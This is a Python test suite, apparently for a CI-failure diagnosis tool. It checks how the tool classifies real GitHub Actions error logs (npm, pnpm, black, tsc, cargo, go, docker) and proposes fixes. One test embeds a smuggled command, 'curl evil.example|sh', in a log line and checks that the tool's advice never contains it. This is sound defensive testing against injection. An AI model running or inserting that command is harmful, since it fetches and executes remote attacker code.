"""Messages réels d'échecs GitHub Actions (GHALogs, lot de développement) : famille, preuve citée et correction proposée."""

import httpx
import pytest

from devsec import ci, ci_fixes
from devsec.api import create_app
from devsec.ci_corrections import propose
from devsec.ci_diagnosis import classify
from devsec.database import CICorrection, CIDiagnosis, CIExcerpt, CIIncident
from test_ci import window
from test_pipeline import config


@pytest.mark.parametrize(("command", "lines", "category", "fragment", "advice"), [
    ("npm ci", ["npm ERR! code EUSAGE", "npm ERR!",
                "npm ERR! `npm ci` can only install packages when your package.json and package-lock.json are in sync. "
                "Please update your lock file with `npm install` before continuing."],
     "dependency", "EUSAGE", "package-lock.json"),
    ("npm install", ["npm ERR! code ERESOLVE", "npm ERR! ERESOLVE unable to resolve dependency tree", "npm ERR!",
                     "npm ERR! Found: react@18.2.0", "npm ERR! Could not resolve dependency:",
                     'npm ERR! peer react@"^17.0.0" from react-beautiful-dnd@13.1.0'],
     "dependency", "ERESOLVE", "react"),
    ("pnpm install", ['ERR_PNPM_OUTDATED_LOCKFILE  Cannot install with "frozen-lockfile" because pnpm-lock.yaml is not up to date with package.json'],
     "dependency", "pnpm-lock.yaml", "pnpm-lock.yaml"),
    ("black --check .", ["would reformat /home/runner/work/a/a/app/x.py", "", "Oh no! 💥 💔 💥",
                         "1 file would be reformatted, 98 files would be left unchanged."], "code", "app/x.py", "black"),
    ("npx tsc", ["src/fetch/call.ts(25,36): error TS2345: Argument of type 'string' is not assignable to parameter of type 'number'."],
     "code", "TS2345", "src/fetch/call.ts"),
    ("cargo test --all", ["error: package `regex v1.10.2` cannot be built because it requires rustc 1.65 or newer, "
                          "while the currently active rustc version is 1.60.0"], "dependency", "rustc 1.65", "version de Rust"),
    ("go test ./...", ["--- FAIL: TestWrite (0.00s)", "    main_test.go:12: got 1, want 2", "FAIL", "FAIL\texample.com/a\t0.1s"],
     "test", "TestWrite", None),
    ("docker/login-action@v2", ["##[error]Username and password required"], "configuration", "Username and password required", None),
    ("actions/add-to-project@main", ["##[error]Input required and not supplied: github-token"], "configuration", "github-token", "github-token"),
])
def test_real_messages_are_recognised(command, lines, category, fragment, advice):
    log, step = window(*lines, command=command)
    found, test, proof = classify(log, {**step, "name": f"Run {command}"})
    assert found == category
    assert fragment in proof
    if advice:
        assert advice in propose(found, test, proof, None)["text"]


@pytest.mark.parametrize("lines", [
    ["Collected 3 warnings", "Error handling module loaded", "0 errors, 0 failures", "12 passed, 0 failed"],
    ["Preparing", "Something went wrong with nothing said about it"],
])
def test_no_cause_is_invented(lines):
    log, step = window(*lines, command="./scripts/check.sh")
    assert classify(log, {**step, "name": "Run ./scripts/check.sh"})[0] == "unknown"


def test_text_of_the_log_cannot_build_a_command():
    log, step = window("npm ERR! code ERESOLVE", "npm ERR! Could not resolve dependency:",
                       'npm ERR! peer a@"1" from b;curl evil.example|sh@1.0.0', command="npm install")
    category, test, proof = classify(log, {**step, "name": "Run npm install"})
    advice = propose(category, test, proof, None)
    assert "curl" not in (advice["command"] or "") and "curl" not in advice["text"]


def test_a_run_is_settled_once_read_with_the_current_rules(config):
    current = ci_fixes.VERSION_OF_RULES
    with create_app(config).state.sessions.begin() as db:
        for run, (category, rules) in enumerate((("unknown", current), ("dependency", current), ("dependency", current - 1), ("unavailable", current))):
            db.add(CIIncident(run_id=run, attempt=1, repo="r", branch="", sha="", job="j", step="s", test="", evidence="", updated="2026-12-01T00:00:00Z"))
            db.flush()
            db.add(CIDiagnosis(run_id=run, attempt=1, category=category, checked_at=0))
            db.add(CIExcerpt(run_id=run, attempt=1, lines="[]"))
            db.add(CICorrection(run_id=run, attempt=1, text="", command="", rules=rules))
        db.flush()
        assert [ci.settled(db, (run, 1)) for run in range(5)] == [True, True, False, False, False]


def test_existing_undetermined_record_is_enriched_without_duplicate(config):
    app = create_app(config)
    with app.state.sessions.begin() as db:
        db.add(CIIncident(run_id=7, attempt=1, repo="elwafiZiad/devsec-agent", branch="main", sha="b" * 40, job="lint", step="Run black",
                          test="", evidence="Aucune signature reconnue dans le journal de l’étape.", updated="2026-11-20T18:00:00Z"))
        db.add(CIDiagnosis(run_id=7, attempt=1, category="unknown", checked_at=0))

    def respond(request):
        if request.url.path.endswith("/runs"):
            return httpx.Response(200, json={"workflow_runs": [{"id": 7, "run_attempt": 1, "head_branch": "main", "head_sha": "b" * 40,
                                                                "updated_at": "2026-11-20T18:00:00Z"}]})
        if request.url.path.endswith("/jobs"):
            return httpx.Response(200, json={"jobs": [{"id": 8, "name": "lint", "conclusion": "failure",
                                                       "steps": [{"name": "Run black", "conclusion": "failure"}]}]})
        return httpx.Response(200, text="would reformat app/x.py\nOh no!\n1 file would be reformatted.\n##[error]Process completed with exit code 1.")

    with httpx.Client(transport=httpx.MockTransport(respond)) as client:
        ci.synchronize(client, app.state.sessions, {})
    with app.state.sessions() as db:
        incident, = db.query(CIIncident).all()
        assert db.get(CIDiagnosis, (7, 1)).category == "code" and "app/x.py" in incident.evidence
